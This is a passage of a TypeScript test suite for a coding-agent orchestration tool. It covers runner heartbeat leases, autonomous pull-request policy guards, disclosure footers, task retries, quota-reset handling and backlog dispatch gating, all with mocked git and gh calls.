          repositoryId: 'agylity',
          repositoryName: 'OtterBoops/agylity',
          prompt: 'Stream the run output',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
        });
        const claimed = coordinator.queue.claimNext({
          runnerId: 'runner-test',
          runnerName: 'test',
        });
        assert.equal(claimed?.id, task.id);
        coordinator.queue.updateTaskStatus(task.id, {
          status: 'executing',
          runnerId: 'runner-test',
        });

        const beat = coordinator.heartbeatTask(task.id, 'runner-test', undefined, 'step 1\nstep 2');
        assert.equal(beat?.applied, true);
        assert.equal(beat?.task.status, 'executing');
        assert.equal(beat?.task.output, 'step 1\nstep 2');

        // A tail-less beat refreshes the lease without blanking what the previous beat delivered.
        const bareBeat = coordinator.heartbeatTask(task.id, 'runner-test');
        assert.equal(bareBeat?.applied, true);
        assert.equal(bareBeat?.task.output, 'step 1\nstep 2');

        const stolen = coordinator.heartbeatTask(task.id, 'runner-other', undefined, 'stolen');
        assert.equal(stolen?.applied, false);
        assert.equal(coordinator.queue.getTask(task.id)?.output, 'step 1\nstep 2');

        // A claimed/executing task with unset runner_id must fail closed, even with an empty runnerId.
        db.getRawDb().prepare('UPDATE swarm_tasks SET runner_id = NULL WHERE id = ?').run(task.id);
        const orphanBeat = coordinator.heartbeatTask(task.id, 'runner-test', undefined, 'orphan');
        assert.equal(orphanBeat?.applied, false);
        const emptyBeat = coordinator.heartbeatTask(task.id, '', undefined, 'empty');
        assert.equal(emptyBeat?.applied, false);
        assert.equal(coordinator.queue.getTask(task.id)?.output, 'step 1\nstep 2');
      } finally {
        db.close();
        cleanup();
      }
    });
  });

  describe('12. Flat Disclosure Footer & Autonomous PR Governance Policy', () => {
    it('always appends flat disclosure footer without agylity[bot] commit authorship', async () => {
      return withQueue('orch_flat_disclosure_', async ({ dir, queue }) => {
        const botTask = queue.enqueue({
          repositoryName: 'agylity',
          repositoryPath: dir,
          prompt: 'Fix bug in auth',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          prPolicy: 'all',
          pushBranch: true,
          autoCreatePr: true,
        });

        const capturedPrompts: string[] = [];
        let capturedCommitEnv: Record<string, string | undefined> | undefined;
        let currentBranch = 'main';
        const executor = new TaskExecutor({
          agyBinPath: 'agy',
          dirExistsFn: () => true,
          prPolicy: 'all',
          execFileFn: async (file, args, opts) => {
            const gitArgs = file === 'git' ? bareGitArgs(args) : [...args];
            if (file === 'agy') {
              const pIdx = args.indexOf('-p');
              if (pIdx >= 0) capturedPrompts.push(String(args[pIdx + 1]));
              return { stdout: 'done', stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'status') {
              return { stdout: ' M src/auth.ts\n', stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'rev-parse' && gitArgs[1] === '--verify') {
              return { stdout: 'base-sha\n', stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'rev-parse' && gitArgs[1] === '--abbrev-ref') {
              return { stdout: `${currentBranch}\n`, stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'checkout' && gitArgs[1] === '-B') {
              currentBranch = gitArgs[2] ?? currentBranch;
              return { stdout: '', stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'checkout') {
              currentBranch = gitArgs[1] ?? currentBranch;
              return { stdout: '', stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'branch' && gitArgs[1] === '-m') {
              currentBranch = gitArgs[3] ?? currentBranch;
              return { stdout: '', stderr: '' };
            }
            if (
              file === 'git' &&
              gitArgs[0] === 'diff' &&
              gitArgs[1] === '--cached' &&
              gitArgs[2] === '--quiet'
            ) {
              throw Object.assign(new Error('staged changes'), { code: 1 });
            }
            if (file === 'git' && gitArgs[0] === 'commit') {
              capturedCommitEnv = opts?.env as Record<string, string | undefined>;
              return { stdout: '[main 1234567] commit', stderr: '' };
            }
            if (file === 'gh' && gitArgs[0] === 'pr') {
              return { stdout: 'https://github.com/OtterBoops/agylity/pull/42\n', stderr: '' };
            }
            return { stdout: 'done', stderr: '' };
          },
        });

        const res = await executor.execute(botTask);
        assert.equal(res.success, true);
        assert.equal(res.prUrl, 'https://github.com/OtterBoops/agylity/pull/42');
        assert.ok(
          capturedPrompts[0]?.includes(
            '<sub>Automated by [Agylity](https://github.com/OtterBoops/agylity) · `gemini-4-hydrogen` (medium)<br>Independent review recommended.</sub>'
          )
        );
        assert.notEqual(capturedCommitEnv?.GIT_AUTHOR_NAME, 'agylity[bot]');
        assert.doesNotMatch(
          capturedCommitEnv?.GIT_AUTHOR_EMAIL ?? '',
          /@users\.noreply\.github\.com$/
        );

        const userTask = queue.enqueue({
          repositoryName: 'agylity',
          repositoryPath: dir,
          prompt: 'User task',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'low' }],
          pushBranch: false,
          autoCreatePr: false,
        });
        await executor.execute(userTask);
        assert.ok(
          capturedPrompts[1]?.includes(
            '<sub>Automated by [Agylity](https://github.com/OtterBoops/agylity) · `gemini-4-hydrogen` (low)<br>Independent review recommended.</sub>'
          )
        );
      });
    });

    it('blocks autonomous PRs and deletes the branch when an agent run modifies code under prPolicy=docs_only', async () => {
      return withQueue('orch_bot_docs_only_block_', async ({ dir, queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          repositoryPath: dir,
          prompt: 'Refactor auth',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          tier: 'routine',
          pushBranch: true,
          autoCreatePr: true,
        });

        const gitInvocations: string[][] = [];
        let currentBranch = 'main';
        const executor = new TaskExecutor({
          agyBinPath: 'agy',
          dirExistsFn: () => true,
          prPolicy: 'docs_only',
          execFileFn: async (file, args) => {
            if (file === 'git') {
              const gitArgs = bareGitArgs(args);
              gitInvocations.push(gitArgs);
              if (gitArgs[0] === 'status') {
                return { stdout: ' M src/auth.ts\n', stderr: '' };
              }
              if (gitArgs[0] === 'rev-parse' && gitArgs[1] === '--verify') {
                return { stdout: 'base-sha\n', stderr: '' };
              }
              if (gitArgs[0] === 'rev-parse' && gitArgs[1] === '--abbrev-ref') {
                return { stdout: `${currentBranch}\n`, stderr: '' };
              }
              if (gitArgs[0] === 'checkout' && gitArgs[1] === '-B') {
                currentBranch = gitArgs[2] ?? currentBranch;
                return { stdout: '', stderr: '' };
              }
              if (gitArgs[0] === 'checkout') {
                currentBranch = gitArgs[1] ?? currentBranch;
                return { stdout: '', stderr: '' };
              }
              if (gitArgs[0] === 'branch' && gitArgs[1] === '-m') {
                currentBranch = gitArgs[3] ?? currentBranch;
                return { stdout: '', stderr: '' };
              }
              if (gitArgs[0] === 'diff' && gitArgs[1] === '--cached' && gitArgs[2] === '--quiet') {
                throw Object.assign(new Error('staged changes'), { code: 1 });
              }
              if (gitArgs[0] === 'diff' && gitArgs.includes('--name-only')) {
                return { stdout: 'src/auth.ts\n', stderr: '' };
              }
            }
            return { stdout: 'done', stderr: '' };
          },
        });

        const res = await executor.execute(task);
        assert.equal(res.success, false);
        assert.equal(res.noChanges, undefined);
        assert.equal(res.branchName, null);
        assert.match(String(res.error), /\[Policy Guard\] Run rejected: PR policy is 'docs_only'/);
        assert.ok(String(res.error).includes('src/auth.ts'));
        assert.ok(!gitInvocations.some((args) => args.includes('push') && !args.includes('stash')));
        assert.ok(gitInvocations.some((args) => args[0] === 'branch' && args[1] === '-D'));
      });
    });

    it('allows autonomous PRs when an agent run modifies only documentation under prPolicy=docs_only', async () => {
      return withQueue('orch_bot_docs_only_allow_', async ({ dir, queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          repositoryPath: dir,
          prompt: 'Update docs',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          tier: 'routine',
          pushBranch: true,
          autoCreatePr: true,
        });

        const gitInvocations: string[][] = [];
        let currentBranch = 'main';
        const executor = new TaskExecutor({
          agyBinPath: 'agy',
          dirExistsFn: () => true,
          prPolicy: 'docs_only',
          execFileFn: async (file, args) => {
            const gitArgs = file === 'git' ? bareGitArgs(args) : [...args];
            if (file === 'git') {
              gitInvocations.push(gitArgs);
              if (gitArgs[0] === 'status') {
                return { stdout: ' M docs/guide.md\n', stderr: '' };
              }
              if (gitArgs[0] === 'rev-parse' && gitArgs[1] === '--verify') {
                return { stdout: 'base-sha\n', stderr: '' };
              }
              if (gitArgs[0] === 'rev-parse' && gitArgs[1] === '--abbrev-ref') {
                return { stdout: `${currentBranch}\n`, stderr: '' };
              }
              if (gitArgs[0] === 'checkout' && gitArgs[1] === '-B') {
                currentBranch = gitArgs[2] ?? currentBranch;
                return { stdout: '', stderr: '' };
              }
              if (gitArgs[0] === 'checkout') {
                currentBranch = gitArgs[1] ?? currentBranch;
                return { stdout: '', stderr: '' };
              }
              if (gitArgs[0] === 'branch' && gitArgs[1] === '-m') {
                currentBranch = gitArgs[3] ?? currentBranch;
                return { stdout: '', stderr: '' };
              }
              if (gitArgs[0] === 'diff' && gitArgs[1] === '--cached' && gitArgs[2] === '--quiet') {
                throw Object.assign(new Error('staged changes'), { code: 1 });
              }
              if (gitArgs[0] === 'diff' && gitArgs.includes('--name-only')) {
                return { stdout: 'docs/guide.md\n', stderr: '' };
              }
            }
            if (file === 'gh' && gitArgs[0] === 'pr') {
              return { stdout: 'https://github.com/OtterBoops/agylity/pull/42\n', stderr: '' };
            }
            return { stdout: 'done', stderr: '' };
          },
        });

        const res = await executor.execute(task);
        assert.equal(res.success, true);
        assert.equal(res.noChanges, undefined);
        assert.equal(res.prUrl, 'https://github.com/OtterBoops/agylity/pull/42');
        assert.ok(gitInvocations.some((args) => args.includes('push') && !args.includes('stash')));
      });
    });

    // Both terminal policies short-circuit the same guard in the executor; only the message and the issues-only prompt injection differ, so they run as one table.
    it('suppresses all PRs and pushes for prPolicy=none and issues_only', async () => {
      const rows = [
        { policy: 'none', prompt: 'Audit only', dirty: ' M README.md\n', injects: false },
        { policy: 'issues_only', prompt: 'Find bugs', dirty: ' M src/index.ts\n', injects: true },
      ] as const;

      for (const row of rows) {
        const { dir, cleanup } = makeTempDir('orch_bot_policy_suppress_');
        const db = new AppDatabase(path.join(dir, 'test.db'));
        try {
          const queue = new TaskQueue(db);
          const task = queue.enqueue({
            repositoryName: 'agylity',
            repositoryPath: dir,
            prompt: row.prompt,
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            tier: 'routine',
            pushBranch: true,
            autoCreatePr: true,
            ...(row.injects ? { prPolicy: 'issues_only' as const } : {}),
          });

          const gitInvocations: string[][] = [];
          let capturedPrompt = '';
          let currentBranch = 'main';
          const executor = new TaskExecutor({
            agyBinPath: 'agy',
            dirExistsFn: () => true,
            prPolicy: row.policy,
            execFileFn: async (file, args) => {
              const gitArgs = file === 'git' ? bareGitArgs(args) : [...args];
              if (file === 'agy') {
                const pIdx = (args as string[]).indexOf('-p');
                if (pIdx >= 0) capturedPrompt = String(args[pIdx + 1] ?? '');
              }
              if (file === 'git') {
                gitInvocations.push(gitArgs);
                if (gitArgs[0] === 'status') {
                  return { stdout: row.dirty, stderr: '' };
                }
                if (gitArgs[0] === 'rev-parse' && gitArgs[1] === '--verify') {
                  return { stdout: 'base-sha\n', stderr: '' };
                }
                if (gitArgs[0] === 'rev-parse' && gitArgs[1] === '--abbrev-ref') {
                  return { stdout: `${currentBranch}\n`, stderr: '' };
                }
                if (gitArgs[0] === 'checkout' && gitArgs[1] === '-B') {
                  currentBranch = gitArgs[2] ?? currentBranch;
                  return { stdout: '', stderr: '' };
                }
                if (gitArgs[0] === 'checkout') {
                  currentBranch = gitArgs[1] ?? currentBranch;
                  return { stdout: '', stderr: '' };
                }
                if (gitArgs[0] === 'branch' && gitArgs[1] === '-m') {
                  currentBranch = gitArgs[3] ?? currentBranch;
                  return { stdout: '', stderr: '' };
                }
                if (
                  gitArgs[0] === 'diff' &&
                  gitArgs[1] === '--cached' &&
                  gitArgs[2] === '--quiet'
                ) {
                  throw Object.assign(new Error('staged changes'), { code: 1 });
                }
              }
              return { stdout: 'done', stderr: '' };
            },
          });

          const label = `prPolicy=${row.policy}`;
          const res = await executor.execute(task);
          assert.equal(res.success, true, label);
          assert.equal(res.noChanges, true, label);
          if (row.injects) {
            assert.ok(capturedPrompt.includes('[Policy: Issues Only'), `${label}: prompt injected`);
          }
          assert.ok(
            res.output.includes(
              `[Policy Guard] Autonomous PR suppressed: PR policy is '${row.policy}'`
            ),
            label
          );
          assert.ok(
            !gitInvocations.some((args) => args.includes('push') && !args.includes('stash')),
            `${label}: no push`
          );
          if (row.injects) {
            assert.ok(
              gitInvocations.some((args) => args[0] === 'branch' && args[1] === '-D'),
              `${label}: branch deleted`
            );
          }
        } finally {
          db.close();
          cleanup();
        }
      }
    });

    it('supports per-routine prPolicy override and clearing back to inherit global', () => {
      return withQueue('orch_routine_policy_override_', ({ queue }) => {
        const routine = queue.createRoutineTask({
          title: 'Hydrogen Triage & Fix',
          prompt: 'Fix issues',
          repositoryId: 'agylity',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          prPolicy: 'all',
        });
        assert.equal(routine.prPolicy, 'all');

        const inherited = queue.updateRoutineTask(routine.id, { prPolicy: null });
        assert.equal(inherited?.prPolicy, undefined);

        const restored = queue.updateRoutineTask(routine.id, { prPolicy: 'none' });
        assert.equal(restored?.prPolicy, 'none');
      });
    });
  });

  describe('13. Retry Origin Sync, Blank-Patch Fallback & Early-Reset Recovery', () => {
    const freshFlashPools = (
      resetTime = new Date(Date.now() + 6 * 3600 * 1000).toISOString()
    ): QuotaSnapshot[] => [
      {
        poolId: 'gemini',
        poolGroup: 'gemini',
        displayName: 'Gemini Flash',
        remainingFraction: 0.8,
        resetTime,
        hoursUntilReset: 6,
        models: ['gemini-4-hydrogen'],
      },
    ];

    const retryConfig = (dir: string) => ({
      coordinatorEnabled: true,
      defaultDispatchModel: 'gemini-4-hydrogen',
      repositories: [
        {
          id: 'agylity',
          name: 'Agylity',
          path: dir,
          cloneUrl: 'https://example.invalid/example.git',
          defaultBranch: 'main',
        },
      ],
    });

    it('retries a failed backlog-tier task and repoints the backlog row at the retried swarm task', async () => {
      return withCoordinator(
        'coord_retry_backlog_',
        (dir) => retryConfig(dir),
        async ({ coordinator }) => {
          coordinator.onQuotaUpdated(freshFlashPools());

          const backlog = coordinator.queue.createBacklogTask({
            title: 'Repoint the backlog origin',
            prompt: 'A retry must carry the origin row to the new task',
            repositoryId: 'agylity',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          });

          const first = await coordinator.dispatch({
            repositoryId: 'agylity',
            prompt: backlog.prompt,
            title: backlog.title,
            tier: 'backlog',
            originId: backlog.id,
            originNumber: backlog.taskNumber,
            originTitle: backlog.title,
            requestedBy: `backlog:${backlog.id}`,
            scheduleMode: 'immediate',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          });
          assert.equal(first.success, true);
          assert.ok(first.taskId, 'the first attempt must enqueue a swarm task');

          await coordinator.reportTaskStatus(first.taskId, {
            status: 'failed',
            error: 'runner crashed',
          });
          const pendingRow = coordinator.queue.getBacklogTask(backlog.id);
          assert.equal(pendingRow?.status, 'pending');
          assert.equal(pendingRow?.lastError, 'runner crashed');

          const finished = coordinator.queue.getTask(first.taskId);
          assert.equal(finished?.status, 'failed');

          const retry = await coordinator.retryTask(finished);
          assert.equal(retry.success, true);
          assert.ok(retry.taskId);
          assert.notEqual(retry.taskId, first.taskId);

          const row = coordinator.queue.getBacklogTask(backlog.id);
          assert.equal(row?.status, 'dispatched');
          assert.equal(row?.swarmTaskId, retry.taskId);
          assert.equal(row?.lastError, undefined);

          const retriedTask = coordinator.queue.getTask(retry.taskId);
          assert.equal(retriedTask?.tier, 'backlog');
          assert.equal(retriedTask?.originId, backlog.id);
          assert.equal(coordinator.queue.getTask(first.taskId)?.status, 'failed');
        }
      );
    });

    it('retries a finished routine-tier task and repoints lastTaskId at the retried task', async () => {
      return withCoordinator(
        'coord_retry_routine_',
        (dir) => retryConfig(dir),
        async ({ coordinator }) => {
          coordinator.onQuotaUpdated(freshFlashPools());

          const routine = coordinator.queue.createRoutineTask({
            title: 'Nightly retention sweep',
            prompt: 'A retry must repoint the routine at the new task',
            repositoryId: 'agylity',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            triggerBeforeResetHours: 12,
          });

          const first = await coordinator.dispatch({
            repositoryId: 'agylity',
            prompt: routine.prompt,
            title: routine.title,
            tier: 'routine',
            originId: routine.id,
            originNumber: routine.taskNumber,
            originTitle: routine.title,
            requestedBy: `routine:${routine.id}`,
            scheduleMode: 'immediate',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
          });
          assert.equal(first.success, true);
          assert.ok(first.taskId, 'the first run must enqueue a swarm task');

          await coordinator.reportTaskStatus(first.taskId, { status: 'completed' });

          const resetTime = '2026-11-09T01:30:44Z';
          coordinator.queue.updateRoutineTask(routine.id, {
            lastTaskId: first.taskId,
            lastTriggeredResetTime: resetTime,
          });

          const retry = await coordinator.retryTask(coordinator.queue.getTask(first.taskId)!);
          assert.equal(retry.success, true);
          assert.ok(retry.taskId);
          assert.notEqual(retry.taskId, first.taskId);

          const row = coordinator.queue.getRoutineTask(routine.id);
          assert.equal(row?.lastTaskId, retry.taskId);
          assert.equal(row?.lastTriggeredResetTime, resetTime);

          const retriedTask = coordinator.queue.getTask(retry.taskId);
          assert.equal(retriedTask?.tier, 'routine');
          assert.equal(retriedTask?.originId, routine.id);
        }
      );
    });

    it('forgets the announced burn kick for a replenished pool without touching other pools', async () => {
      return withTempDir('coord_early_reset_kick_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));

        try {
          const configStore = new ConfigStore(db, {
            coordinatorEnabled: true,
            poolGroupPolicies: {
              claude: { alertsEnabled: true, dispatchEnabled: true },
              gemini: { alertsEnabled: true, dispatchEnabled: true },
            },
            repositories: [{ id: 'agylity', name: 'Agylity', path: dir, defaultBranch: 'main' }],
          });

          const notices: InfoNotice[] = [];
          const coordinator = new Coordinator({
            configStore,
            notifier: {
              channelName: 'test',
              initialize: async () => {},
              notifyQuotaAlert: async () => ({ delivered: true, results: {} }),
              notifyDispatchStatus: async () => {},
              notifyInfo: async (notice) => {
                notices.push(notice);
              },
              shutdown: async () => {},
            },
          });

          coordinator.queue.createRoutineTask({
            title: 'Claude burn',
            prompt: 'Burn the claude pool',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            triggerBeforeResetHours: 12,
            minHeadroomPercent: 10,
          });
          const hydrogenRoutine = coordinator.queue.createRoutineTask({
            title: 'Hydrogen burn',
            prompt: 'Burn the flash pool',
            repositoryId: 'agylity',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            triggerBeforeResetHours: 12,
            minHeadroomPercent: 10,
          });

          const resetTime = '2026-11-08T01:30:44Z';
          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.5,
              resetTime,
              hoursUntilReset: 10,
              models: ['Claude Sonnet'],
            },
            {
              poolId: 'gemini',
              poolGroup: 'gemini',
              displayName: 'Gemini Flash',
              remainingFraction: 0.5,
              resetTime,
              hoursUntilReset: 10,
              models: ['gemini-4-hydrogen'],
            },
          ];

          const first = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(first.length, 2);
          assert.deepEqual(notices.map((n) => n.poolGroup).sort(), ['claude', 'gemini']);

          for (const task of first) {
            await coordinator.reportTaskStatus(task.id, { status: 'completed' });
          }

          const claudeKicks = () => notices.filter((n) => n.poolGroup === 'claude').length;
          const hydrogenKicks = () => notices.filter((n) => n.poolGroup === 'gemini').length;

          coordinator.onEarlyQuotaReset([
            {
              poolId: 'claude',
              displayName: 'Claude and GPT models',
              previousRemainingFraction: 0.15,
              remainingFraction: 0.95,
              previousResetTime: resetTime,
              resetTime: '2026-11-09T01:30:44Z',
            },
          ]);

          const afterReset = await coordinator.triggerEligibleRoutines(snapshots);
          assert.equal(claudeKicks(), 2);
          assert.ok(afterReset.some((t) => t.tier === 'routine' && t.poolGroup === 'claude'));
          assert.equal(hydrogenKicks(), 1);
          assert.equal(notices.length, 3);
          assert.equal(
            coordinator.queue.getRoutineTask(hydrogenRoutine.id)?.lastTriggeredResetTime,
            resetTime
          );
        } finally {
          db.close();
        }
      });
    });

    it('resets lastTriggeredResetTime only on routines stamped for the replenished cycle', () => {
      return withCoordinator(
        'coord_early_reset_routine_',
        {
          coordinatorEnabled: true,
          defaultDispatchModel: 'gemini-4-hydrogen',
        },
        ({ coordinator }) => {
          const previousResetTime = '2026-11-08T01:30:44Z';
          const resetTime = '2026-11-09T01:30:44Z';
          const staleCycle = '2026-11-07T01:30:44Z';

          const stamped = coordinator.queue.createRoutineTask({
            title: 'Claude pre-reset burn',
            prompt: 'Burn the cycle that just reset early',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            triggerBeforeResetHours: 12,
          });
          coordinator.queue.updateRoutineTask(stamped.id, {
            lastTriggeredResetTime: previousResetTime,
          });

          const nextCycle = coordinator.queue.createRoutineTask({
            title: 'Claude later cycle',
            prompt: 'Stamped for a different cycle',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            triggerBeforeResetHours: 12,
          });
          coordinator.queue.updateRoutineTask(nextCycle.id, { lastTriggeredResetTime: staleCycle });

          coordinator.onEarlyQuotaReset([
            {
              poolId: 'claude',
              displayName: 'Claude and GPT models',
              previousRemainingFraction: 0.15,
              remainingFraction: 0.95,
              previousResetTime,
              resetTime,
            },
          ]);

          assert.equal(
            coordinator.queue.getRoutineTask(stamped.id)?.lastTriggeredResetTime,
            undefined
          );
          assert.equal(
            coordinator.queue.getRoutineTask(nextCycle.id)?.lastTriggeredResetTime,
            staleCycle
          );
        }
      );
    });

    it('clears only the replenished pool cycle on a routine spanning two pools', () => {
      return withCoordinator(
        'coord_early_reset_multi_pool_',
        {
          coordinatorEnabled: true,
          defaultDispatchModel: 'gemini-4-hydrogen',
        },
        ({ coordinator }) => {
          const routine = coordinator.queue.createRoutineTask({
            title: 'Two-pool cascade',
            prompt: 'Burn whichever pool is open',
            repositoryId: 'agylity',
            cascade: [
              { model: 'claude-sonnet-5-5', effort: 'high' },
              { model: 'gemini-4-hydrogen', effort: 'medium' },
            ],
            triggerBeforeResetHours: 12,
          });
          const claudeCycle = '2026-11-08T01:30:44Z';
          const hydrogenCycle = '2026-11-08T01:30:44Z';
          coordinator.queue.updateRoutineTask(routine.id, {
            lastTriggeredResetTime: claudeCycle,
            lastTriggeredCycles: { claude: claudeCycle, gemini: hydrogenCycle },
          });

          // An early reset whose reported times never match the stamp, only the pooled cycle key.
          coordinator.onEarlyQuotaReset([
            {
              poolId: 'claude:claude-sonnet-5-5',
              displayName: 'Claude and GPT models',
              previousRemainingFraction: 0.1,
              remainingFraction: 0.9,
              previousResetTime: '2026-11-07T01:30:44Z',
              resetTime: '2026-11-09T01:30:44Z',
            },
          ]);

          const updated = coordinator.queue.getRoutineTask(routine.id);
          assert.deepEqual(updated?.lastTriggeredCycles, { gemini: hydrogenCycle });
          assert.equal(updated?.lastTriggeredResetTime, claudeCycle);
        }
      );
    });

    it('stamps routine cycles on the 5h window so multi-window pre-reset burns re-arm', async () => {
      return withCoordinator(
        'coord_5h_rearm_',
        (dir) => ({
          coordinatorEnabled: true,
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
          repositories: [
            {
              id: 'agylity',
              name: 'OtterBoops/agylity',
              path: dir,
              defaultBranch: 'main',
            },
          ],
        }),
        async ({ coordinator }) => {
          const routine = coordinator.queue.createRoutineTask({
            title: 'Multi-window burn',
            prompt: 'Burn across 5h windows',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'low' }],
            triggerBeforeResetHours: 12,
          });

          const weeklyReset = new Date(Date.now() + 10 * 3600_000).toISOString();
          const window1Reset = new Date(Date.now() + 4.9 * 3600_000).toISOString();
          const window2Reset = new Date(Date.now() + 9.9 * 3600_000).toISOString();

          const makeClaudePool = (shortTermReset: string): QuotaSnapshot[] => [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.6,
              resetTime: weeklyReset,
              hoursUntilReset: 10,
              models: ['Claude Sonnet 5.5'],
              shortTerm: {
                bucketId: '3p-5h',
                displayName: 'Five Hour Limit Remaining',
                window: '5h',
                remainingFraction: 0.9,
                resetTime: shortTermReset,
                hoursUntilReset: 4.9,
              },
            },
          ];

          const first = await coordinator.triggerEligibleRoutines(makeClaudePool(window1Reset));
          assert.equal(first.length, 1);
          const afterFirst = coordinator.queue.getRoutineTask(routine.id);
          assert.ok(afterFirst);
          assert.equal(afterFirst.lastTriggeredCycles.claude, window1Reset);

          coordinator.queue.updateTaskStatus(first[0]!.id, {
            status: 'no_changes',
            output: 'done',
          });

          assert.equal(
            coordinator.computeRoutineEligibility(afterFirst, makeClaudePool(window1Reset)).state,
            'cycle_complete'
          );
          const sameWindow = await coordinator.triggerEligibleRoutines(
            makeClaudePool(window1Reset)
          );
          assert.equal(sameWindow.length, 0);

          assert.equal(
            coordinator.computeRoutineEligibility(afterFirst, makeClaudePool(window2Reset)).state,
            'ready'
          );
          const secondWindow = await coordinator.triggerEligibleRoutines(
            makeClaudePool(window2Reset)
          );
          assert.equal(secondWindow.length, 1);
          const afterSecond = coordinator.queue.getRoutineTask(routine.id);
          assert.equal(afterSecond?.lastTriggeredCycles.claude, window2Reset);
        }
      );
    });

    it('keeps the stored routine and backlog text when a patch supplies only blank fields', () => {
      return withQueue('coord_blank_patch_fallback_', ({ queue }) => {
        const routine = queue.createRoutineTask({
          title: 'Routine title',
          prompt: 'Routine prompt',
          repositoryId: 'agylity',
          cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
        });
        const patchedRoutine = queue.updateRoutineTask(routine.id, {
          title: '   ',
          prompt: '',
          repositoryId: '  ',
        });
        assert.equal(patchedRoutine?.title, 'Routine title');
        assert.equal(patchedRoutine?.prompt, 'Routine prompt');
        assert.equal(patchedRoutine?.repositoryId, 'agylity');
        assert.equal(
          queue.updateRoutineTask(routine.id, { title: ' Renamed routine ' })?.title,
          'Renamed routine'
        );

        const backlog = queue.createBacklogTask({
          title: 'Backlog title',
          prompt: 'Backlog prompt',
          repositoryId: 'agylity',
        });
        const patchedBacklog = queue.updateBacklogTask(backlog.id, {
          title: '',
          prompt: ' \t ',
          repositoryId: ' ',
        });
        assert.equal(patchedBacklog?.title, 'Backlog title');
        assert.equal(patchedBacklog?.prompt, 'Backlog prompt');
        assert.equal(patchedBacklog?.repositoryId, 'agylity');
        assert.equal(
          queue.updateBacklogTask(backlog.id, { prompt: ' Rewritten prompt ' })?.prompt,
          'Rewritten prompt'
        );
      });
    });
  });

  describe('14. Backlog tier gating, immediate claimability & unclaimed expiry', () => {
    // 100h out is deliberately far outside any pre-reset burn window, so a spawn here can only be the backlog tier's own path.
    const hydrogenPools = (remainingFraction: number, hoursUntilReset = 100): QuotaSnapshot[] => [
      {
        poolId: 'gemini',
        poolGroup: 'gemini',
        displayName: 'Gemini Flash',
        remainingFraction,
        resetTime: new Date(Date.now() + hoursUntilReset * 3600 * 1000).toISOString(),
        hoursUntilReset,
        models: ['gemini-4-hydrogen'],
      },
    ];

    const backlogConfig = (dir: string) => ({
      coordinatorEnabled: true,
      backlogAutoDispatch: true,
      defaultDispatchModel: 'gemini-4-hydrogen',
      repositories: [
        {
          id: 'agylity',
          name: 'OtterBoops/agylity',
          path: dir,
          cloneUrl: 'https://example.invalid/agylity.git',
          defaultBranch: 'main',
        },
      ],
    });

    const createOrigin = (coordinator: Coordinator, title: string) =>
      coordinator.queue.createBacklogTask({
        title,
        prompt: `Prompt for ${title}`,
        repositoryId: 'agylity',
        cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
      });

    it('runs one backlog task at a time and only picks the next item once the first is terminal', async () => {
      return withCoordinator(
        'coord_backlog_gate_',
        (dir) => backlogConfig(dir),
        async ({ coordinator }) => {
          const pools = hydrogenPools(0.8);

          const first = createOrigin(coordinator, 'First backlog item');
          const second = createOrigin(coordinator, 'Second backlog item');
          assert.equal(coordinator.queue.getBacklogTask(first.id)?.status, 'pending');
          assert.equal(coordinator.queue.getBacklogTask(second.id)?.status, 'pending');

          const firstTick = await coordinator.triggerEligibleAutonomousTasks(pools);
          assert.equal(firstTick.length, 1);
          const run = firstTick[0]!;
          assert.equal(run.tier, 'backlog');
          assert.equal(run.originId, first.id);
          assert.equal(coordinator.queue.getBacklogTask(first.id)?.status, 'dispatched');
          assert.equal(coordinator.queue.getBacklogTask(first.id)?.attemptCount, 1);
          assert.equal(coordinator.queue.getBacklogTask(first.id)?.swarmTaskId, run.id);
          assert.equal(coordinator.queue.getBacklogTask(second.id)?.status, 'pending');
          assert.equal(coordinator.queue.countActiveBacklogTasks(), 1);

          const queuedTick = await coordinator.triggerEligibleAutonomousTasks(pools);
          assert.equal(queuedTick.length, 0);
          assert.equal(coordinator.queue.getBacklogTask(second.id)?.status, 'pending');
          assert.equal(coordinator.queue.getBacklogTask(second.id)?.attemptCount, 0);
          assert.equal(coordinator.queue.countActiveBacklogTasks(), 1);

          coordinator.queue.updateTaskStatus(run.id, { status: 'completed', durationMs: 25 });
          assert.equal(coordinator.reconcileBacklogOrigins(), 1);
          assert.equal(coordinator.queue.getBacklogTask(first.id)?.status, 'completed');
          assert.equal(coordinator.queue.countActiveBacklogTasks(), 0);

